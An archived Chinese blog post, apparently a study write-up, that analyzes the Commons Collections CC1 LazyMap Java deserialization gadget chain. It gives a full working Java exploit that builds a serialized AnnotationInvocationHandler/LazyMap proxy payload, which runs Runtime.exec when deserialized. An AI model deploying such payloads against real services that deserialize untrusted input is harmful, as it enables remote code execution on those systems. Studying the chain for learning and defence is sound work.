---
title: Java反序列化 CC1-LazyMap链
author: Jasper_sec
blog_name: Jasper_sec
blog_url: https://jaspersec.top/
source_url: https://jaspersec.top/posts/1914772217.html
published_at: '2023-12-23'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Java
- CC
- 反序列化
summary: 参考链接https://y0n3er.github.io/undefined/36068.htmlhttps://www.bilibili.com/video/BV1yP4y1p7N7/ 攻击链分析这里直接用ysoserial上的链子，和TransformedMap对比一下可以看到，把TransformedMap改成L...
license: 版权归原作者所有
content_hash: sha256:95c00512d211eca328943e46d02a7fa2c375fed6f83b4db1b1ce4d1961e32af4
---

> **原文标题**：Java反序列化 CC1-LazyMap链
> **作者 / 博客**：Jasper_sec（[Jasper_sec](https://jaspersec.top/)）
> **原文链接**：<https://jaspersec.top/posts/1914772217.html>
> **发布日期**：2023-12-23 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 参考链接

<https://y0n3er.github.io/undefined/36068.html>
<https://www.bilibili.com/video/BV1yP4y1p7N7/>

# 攻击链分析

这里直接用ysoserial上的链子，和TransformedMap对比一下
可以看到，把TransformedMap改成LazyMap了，然后两个AnnotationInvacationHandler

![image.png](./images/01.webp)

下面分析一下gadget链子：

1. InvokerTransformer.transform()能够执行命令
2. LazyMap.get()能够调用xxx.transform()，xxx对象可控
3. AnnotationInvocationHandler.invoke()调用了xxx.get()，xxx对象可控
4. AnnotationInvocationHandler.readObject()调用了xxx.entrySet()，**xxx可控制为代理对象**

# 编写EXP

前面和TransformedMap一样，这里直接从LazyMap开始。

## LazyMap.get()

get()里调用了factory.transform(key)，用了ConstantTransformer辅助类，就不用管这个key参数

![image.png](./images/02.webp)

map和factory都是可以控制的，factory传那个chainedTransformer对象，map绕绕if判断就好

![image.png](./images/03.webp)

尝试构造EXP：

```java
Transformer[] transformers =  new Transformer[]{
        new ConstantTransformer(Runtime.class),
        new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
        new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class}, new Object[]{null,null}),
        new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"Calc"})
};
Transformer chainedTransformer = new ChainedTransformer(transformers);
HashMap<Object,Object> hashMap = new HashMap<>();
hashMap.put("key","value");
Map lazyMap = (Map) LazyMap.decorate(hashMap,chainedTransformer);
lazyMap.get("Jasper");
```

![image.png](./images/04.webp)

## AnnotationInvocationHandler.invoke()

这个invoke()实际上就是**动态代理**用的，创建代理对象语句Proxy.newProxyInstance()的参数里如果传了这个AnnotationInvocationHandler的对象，**创建出来的代理对象不管调什么方法都会走进invoke()方法**。

![image.png](./images/05.webp)

memberValues也是可控的，这里要传LazyMap的对象lazymap

![image.png](./images/06.webp)

## AnnotationInvocationHandler.readObject()

这里其实不一定要这个类，只要找到能控制传一个代理对象.方法()的类就行
上面知道这个memberValues是可控的，这里的我们传lazyMap对象的代理对象lazyMapProxy
lazyMapProxy.entrySet()就会走进上面的invoke()

![image.png](./images/07.webp)

## 最终EXP

```java
public class TestCC1  {
    public static void main(String[] args) throws Exception{
        //CC1-TransformedMap
//        Transformer[] transformers =  new Transformer[]{
//                new ConstantTransformer(Runtime.class),
//                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
//                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class}, new Object[]{null,null}),
//                new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"Calc"})
//        };
//        Transformer chainedTransformer = new ChainedTransformer(transformers);
//
//        HashMap<Object,Object> hashMap = new HashMap<>();
//        hashMap.put("value","Jasper");
//        Map<Object,Object> transformedMap = TransformedMap.decorate(hashMap,null,chainedTransformer);
//        Class aihClass = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
//        Constructor aihConstructor = aihClass.getDeclaredConstructor(Class.class,Map.class);
//        aihConstructor.setAccessible(true);
//        Object o = aihConstructor.newInstance(Target.class,transformedMap);
//        serialize(o);
//        unserialize();
        //CC1-LazyMap
        Transformer[] transformers =  new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class}, new Object[]{null,null}),
                new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"Calc"})
        };
        Transformer chainedTransformer = new ChainedTransformer(transformers);
        HashMap<Object,Object> hashMap = new HashMap<>();
        hashMap.put("key","value");
        Map lazyMap = (Map) LazyMap.decorate(hashMap,chainedTransformer);
//        lazyMap.get("Jasper");
        Class<?> aihClass = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor aihConstuctor = aihClass.getDeclaredConstructor(Class.class,Map.class);
        aihConstuctor.setAccessible(true);
        InvocationHandler aih = (InvocationHandler) aihConstuctor.newInstance(Override.class,lazyMap);
        Map lazyMapProxy = (Map) Proxy.newProxyInstance(lazyMap.getClass().getClassLoader(), lazyMap.getClass().getInterfaces(),aih);

        InvocationHandler aih2 = (InvocationHandler) aihConstuctor.newInstance(Override.class,lazyMapProxy);
        serialize(aih2);
        unserialize();
    }

    public static void serialize(Object o) throws Exception{
        FileOutputStream fos = new FileOutputStream("object.ser");
        ObjectOutputStream os = new ObjectOutputStream(fos);
        os.writeObject(o);

        System.out.println("序列化完成...");
    }

    public static void unserialize() throws Exception{
        FileInputStream fis = new FileInputStream("object.ser");
        ObjectInputStream ois = new ObjectInputStream(fis);
        //反序列化执行readObject()方法
        Object o =  ois.readObject();
        ois.close();
        fis.close();

        System.out.println("反序列化完成...");
    }
}
```

![image.png](./images/08.webp)

# 小结

经过之前跟的链子，这条跟起来十分轻松，主要是学习动态代理花了不少时间，基础有点差。
